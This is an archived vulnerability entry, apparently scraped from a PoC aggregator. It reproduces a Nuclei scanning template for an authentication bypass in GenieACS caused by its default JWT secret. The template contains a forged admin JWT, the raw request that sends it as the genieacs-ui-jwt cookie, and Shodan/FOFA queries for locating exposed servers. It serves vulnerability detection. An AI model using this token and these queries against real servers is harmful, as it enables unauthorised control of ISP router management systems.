---
title: 'genieacs-default-jwt: GenieACS - Authentication Bypass (Default JWT Secret)'
cve: ''
severity: 高危
type: ''
vendor: genieacs
product: GenieACS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/genieacs-default-jwt.yaml
biupoc_url: https://poc.biu.life/ti/FW19t6Y1wsp0fPzffbbERl9v75JI_kktIvNFPsWaBS9n_ltDTB_6WIzdNB0nMeEzU0yW7FIHxEmuEYnbyAy_lWl6iRJXIRi_naxLUyyIZMThu8gY9kM-tqB2Axru
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/genieacs-default-jwt.yaml
- https://forum.genieacs.com/t/ui-jwt-secret-is-not-set-genieacs-1-2-3/1179
- https://forum.genieacs.com/t/how-to-pass-ui-jwt-secret-argument-to-supply-the-secret-key-used-for-signing-browser-cookies/1754
- https://forum.genieacs.com/t/unable-to-log-in-to-the-genieacs-web-console/382
- https://www.linkedin.com/posts/shaikarifali_genieacs-default-jwt-secret-high-activity-7079361606593253376-LUl-
- https://x.com/DhiyaneshDK/status/1673565959075041280
---

# genieacs-default-jwt: GenieACS - Authentication Bypass (Default JWT Secret)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FW19t6Y1wsp0fPzffbbERl9v75JI_kktIvNFPsWaBS9n_ltDTB_6WIzdNB0nMeEzU0yW7FIHxEmuEYnbyAy_lWl6iRJXIRi_naxLUyyIZMThu8gY9kM-tqB2Axru) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：GenieACS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

GenieACS, an Auto Configuration Server (ACS) for TR-069 enabled routers and similar devices, is vulnerable to authentication bypass due to the use of a default JWT secret. During installation, if the default JWT secret "secret" is not changed, an attacker can create a JWT token, sign it, and use this token to log into the GenieACS UI interface. The attack is carried out by setting a cookie named "genieacs-ui-jwt" with its value being the JWT token.

## PoC

```yaml
id: genieacs-default-jwt

info:
  name: GenieACS - Authentication Bypass (Default JWT Secret)
  author: DhiyaneshDK,pussycat0x
  severity: high
  description: |
    GenieACS, an Auto Configuration Server (ACS) for TR-069 enabled routers and similar devices, is vulnerable to authentication bypass due to the use of a default JWT secret. During installation, if the default JWT secret "secret" is not changed, an attacker can create a JWT token, sign it, and use this token to log into the GenieACS UI interface. The attack is carried out by setting a cookie named "genieacs-ui-jwt" with its value being the JWT token.
  reference:
    - https://0x00sec.org/t/genieacs-and-the-tale-of-default-jwt-secret/32738
  classification:
    cwe-id: CWE-798
    cpe: cpe:2.3:a:genieacs:genieacs:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: genieacs
    product: genieacs
    shodan-query:
      - http.html:"genieacs"
      - http.favicon.hash:-2098066288
    fofa-query:
      - body="genieacs"
      - icon_hash=-2098066288
  tags: misconfig,jwt,genieacs,default-jwt,vuln
variables:
  cookie_name: genieacs-ui-jwt
  default_jwt_secret: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwiYXV0aE1ldGhvZCI6ImxvY2FsIiwiaWF0IjoxNzgyNTc0NDEyfQ.y2JaygP5n4WBYQ_dytgS0qet0b6KvtT31UJWqee4L6c

http:
  - raw:
      - |
        GET /api/presets/?filter=true HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json, text/*
        Cookie: {{cookie_name}}={{default_jwt_secret}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"provision":'
          - '"provisionArgs":'
        condition: and

      - type: word
        part: header
        words:
          - application/json

      - type: status
        status:
          - 200

    extractors:
      - type: dsl
        dsl:
          - '"JWT Secret 👉 " + cookie_name + "=" + default_jwt_secret'
# digest: 4a0a0047304502207a4a1703918930ade274dba8a8a61268e30e31641cdc11f8a9d544aa32636ae202210094d06b6bdce8dc516a08b419f5b9f89d31bc3b69bbe37a5204510c8bdf1f4757:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_genieacs-default-jwt-genieacs-authentication-bypass-default-jwt-secret.yaml`](../../pocs/2025/2025_genieacs-default-jwt-genieacs-authentication-bypass-default-jwt-secret.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/genieacs-default-jwt.yaml
- https://forum.genieacs.com/t/ui-jwt-secret-is-not-set-genieacs-1-2-3/1179
- https://forum.genieacs.com/t/how-to-pass-ui-jwt-secret-argument-to-supply-the-secret-key-used-for-signing-browser-cookies/1754
- https://forum.genieacs.com/t/unable-to-log-in-to-the-genieacs-web-console/382
- https://www.linkedin.com/posts/shaikarifali_genieacs-default-jwt-secret-high-activity-7079361606593253376-LUl-
- https://x.com/DhiyaneshDK/status/1673565959075041280
